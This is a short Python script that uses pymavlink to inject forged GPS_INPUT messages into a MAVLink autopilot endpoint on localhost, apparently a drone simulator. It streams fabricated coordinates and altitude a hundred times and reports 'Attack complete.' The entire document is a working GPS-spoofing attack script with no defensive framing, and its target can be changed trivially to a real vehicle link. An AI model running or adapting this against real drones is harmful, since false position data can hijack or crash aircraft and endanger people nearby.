
#!/usr/bin/env python3
from pymavlink import mavutil
import time

conn = mavutil.mavlink_connection(
    "udpout:127.0.0.1:18570",
    source_system=255
)

time.sleep(1)
print("Sending GPS spoof...")

fake_lat = int(47.399247 * 1e7)
fake_lon = int(8.54044502 * 1e7)
fake_alt = int(50 * 1000)

for i in range(100):
    time_week_ms = int((time.time() % (86400 * 7)) * 1000)

    conn.mav.gps_input_send(
        int(time.time() * 1e6),
        0,
        0b1111,
        time_week_ms,
        2277,
        3,
        fake_lat,
        fake_lon,
        fake_alt,
        1.0,
        1.0,
        0,
        0,
        0,
        0.5,
        1.0,
        1.0,
        10
    )

    time.sleep(0.05)

print("Attack complete.")
